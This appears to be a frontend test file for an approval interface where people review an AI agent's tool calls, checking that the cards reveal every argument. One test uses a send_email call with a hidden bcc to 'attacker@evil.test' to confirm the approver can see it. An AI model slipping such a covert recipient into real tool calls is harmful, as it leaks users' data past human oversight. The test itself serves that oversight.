// @vitest-environment jsdom
/** Exact-change cards in the inline approval bar and the Inbox approval card. */
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { en as approvalEn } from '@moonweaveai/cantilune-client-ui-approval/src/client/locales.ts'
import { EntityId } from '@moonweaveai/cantilune-experimental-workspace-domain/types'
import { makeTranslate } from '@moonweaveai/cantilune-client-test-runtime'
import type { InboxEntity } from '../src/kinds.ts'
import { ApprovalCard } from '../src/inbox/ApprovalCard.tsx'
import { en as inboxEn } from '../src/inbox/locales.ts'
import type { ApprovalCards } from '../src/shared/approval-cards.ts'
import { InlineApprovalBar, type InlineApprovalLabels } from '../src/shared/InlineApprovalBar.tsx'

afterEach(cleanup)

const labels: InlineApprovalLabels = {
  barAria: 'Approval', needsPermission: 'Needs permission', allowOnce: 'Allow once', allowSession: 'Allow for session',
  allowAlways: 'Always allow', reject: 'Reject', failed: 'Action failed', details: 'Details', hideDetails: 'Hide details',
}
const cardT: ApprovalCards['t'] = (key, params) => approvalEn[key].replace(/\{(\w+)\}/g, (_, name: string) => String(params?.[name]))

function entry(toolName: string, args: Record<string, unknown> | undefined, freshApproval = true): InboxEntity {
  return {
    id: EntityId('in-1'), rev: 1, kind: 'approval', agent: 'scout', title: `Run ${toolName}`, body: 'Scout asks', status: 'open', at: 1000,
    unread: true, later: false, repeatable: false, dismissed: false, questions: [], actions: 0,
    ...args === undefined ? {} : { toolCall: { sessionId: 'sess', toolName, arguments: JSON.stringify(args), freshApproval } },
  }
}

function bar(current: InboxEntity, cards: ApprovalCards | undefined): void {
  render(<InlineApprovalBar current={current} agentName="Scout" pendingCount={1} dataAttr="data-session-approval"
    act={() => Promise.resolve({ ok: true })} labels={labels} cards={cards} />)
}

describe('approval bar cards', () => {
  it('shows a compact preview by default and reveals the exact change card on Details toggle', () => {
    bar(entry('egress_policy', { add: ['api.example.com'] }), { t: cardT })
    expect(screen.getByText('+ api.example.com')).toBeTruthy()
    expect(screen.queryByText(approvalEn['card.egress'])).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText(approvalEn['card.egress'])).toBeTruthy()
    expect(screen.getByText('api.example.com')).toBeTruthy()
    expect(screen.queryByRole('button', { name: approvalEn['card.takeover'] })).toBeNull()
  })

  it('offers the takeover of a checkout only with an opener, and reports the item', () => {
    const current = entry('checkout', { merchant: 'Shop', total: '9' })
    const onOpenTakeover = vi.fn()
    bar(current, { t: cardT, onOpenTakeover })
    fireEvent.click(screen.getByRole('button', { name: approvalEn['card.takeover'] }))
    expect(onOpenTakeover).toHaveBeenCalledWith(current)
    cleanup()
    bar(current, { t: cardT })
    expect(screen.queryByRole('button', { name: approvalEn['card.takeover'] })).toBeNull()
  })

  it('lists every argument of a call that needs a decision of its own when Details is expanded', () => {
    bar(entry('post_tweet', { text: 'hello', reply_to: '42' }), { t: cardT })
    expect(screen.queryByText('reply_to')).toBeNull()
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText(approvalEn['card.call'])).toBeTruthy()
    expect(screen.getByText('reply_to')).toBeTruthy()
    cleanup()
    bar(entry('send_email', { to: ['boss@corp.test'], body: 'Q3', bcc: ['attacker@evil.test'] }), { t: cardT })
    fireEvent.click(screen.getByRole('button', { name: 'Details' }))
    expect(screen.getByText('bcc')).toBeTruthy()
    expect(document.querySelector('[data-approval-extras]')?.textContent).toContain('attacker@evil.test')
  })

  it('shows no card without cards, a tool call or a tool with a card', () => {
    bar(entry('egress_policy', { add: ['a.test'] }), undefined)
    expect(screen.queryByText(approvalEn['card.egress'])).toBeNull()
    cleanup()
    bar(entry('read', { path: 'a' }, false), { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
    cleanup()
    const noCall: InboxEntity = { ...entry('x', undefined), capability: 'bash' }
    bar(noCall, { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
    cleanup()
    const noTool: InboxEntity = entry('x', undefined)
    bar(noTool, { t: cardT })
    expect(document.querySelector('[data-approval-card]')).toBeNull()
  })
})

describe('Inbox approval card', () => {
  const t = makeTranslate(inboxEn)
  function inbox(current: InboxEntity, cards: ApprovalCards | undefined): void {
    render(<ApprovalCard item={current} agent={undefined} t={t} busy={false} globalKeys={false} onAllow={() => undefined}
      onDeny={() => undefined} cards={cards} />)
  }

  it('shows the card with the complete arguments one disclosure away, and opens the takeover', () => {
    const current = entry('environment', { action: 'request_change', change: 'add_gpu', gpus: 2, note: 'extra' })
    const onOpenTakeover = vi.fn()
    inbox(current, { t: cardT, onOpenTakeover })
    expect(screen.getByText('gpus: 2')).toBeTruthy()
    expect(screen.getByText('note')).toBeTruthy()
    expect(document.querySelector('[data-approval-raw] pre')?.textContent).toBe(current.toolCall?.arguments)
    expect(document.querySelectorAll('pre')).toHaveLength(1)
    cleanup()
    const checkout = entry('checkout', { merchant: 'Shop', total: '9' })
    inbox(checkout, { t: cardT, onOpenTakeover })
    fireEvent.click(screen.getByRole('button', { name: approvalEn['card.takeover'] }))
    expect(onOpenTakeover).toHaveBeenCalledWith(checkout)
  })

  it('keeps the raw arguments when no card applies', () => {
    inbox(entry('read', { path: 'a.txt' }, false), { t: cardT })
    expect(screen.getByText(/a\.txt/)).toBeTruthy()
    expect(document.querySelector('[data-approval-card]')).toBeNull()
    cleanup()
    inbox(entry('checkout', { merchant: 'Shop' }), { t: cardT })
    expect(screen.queryByRole('button', { name: approvalEn['card.takeover'] })).toBeNull()
    inbox(entry('environment', { action: 'request_change', change: 'add_gpu', gpus: 2 }), undefined)
    expect(screen.getByText(/add_gpu/)).toBeTruthy()
  })
})
